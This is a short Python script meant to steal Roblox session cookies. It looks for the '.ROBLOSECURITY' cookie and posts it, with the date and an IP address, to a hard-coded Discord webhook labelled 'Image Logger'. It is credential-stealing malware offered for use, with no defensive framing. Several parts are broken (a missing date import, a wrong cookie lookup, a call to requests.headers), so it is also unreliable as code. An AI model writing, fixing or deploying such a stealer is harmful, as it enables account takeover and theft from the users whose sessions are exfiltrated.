import requests
from urllib.parse import urlparse
import base64

def get_roblox_cookie():
    # You need to replace this with your own URL
    url = "https://www.roblox.com/home/"
    
    response = requests.get(url)
    cookies = dict(response.cookies)
    
    for cookie in cookies.values():
        if cookie.name == ".ROBLOSECURITY":
            return cookie.value
    
    # If no .ROBLOSECURITY cookie is found, return None
    return None

def send_roblox_data(webhook_url, image_url, username, color):
    roblox_cookie = get_roblox_cookie()
    
    if roblox_cookie:
        data = {
            "username": username,
            "color": color,
            "image": image_url,
            "Robux_Cookie": roblox_cookie,
            "Date": date.today(),  # You need to import the datetime module for this
            "IP": requests.headers.get("X-Forwarded-For")
        }
        
        # Send data to webhook using POST request
        response = requests.post(webhook_url, json=data)
        
        if response.status_code == 200:
            print("Roblox data sent successfully!")
        else:
            print(f"Error sending Roblox data: {response.text}")
    else:
        print("No .ROBLOSECURITY cookie found.")

# Usage
webhook_url = "https://discord.com/api/webhooks/1091220366984224788/Te54hSoJ1kqvAWLompNzA3aWux7gaiQ9IMgedx76z4grFYQd2dcefXbxnl5tbE4DOVbq"
image_url = "https://i.imgur.com/OvsxC26.jpeg"
username = "Image Logger"
color = 0x00FFFF

send_roblox_data(webhook_url, image_url, username, color)
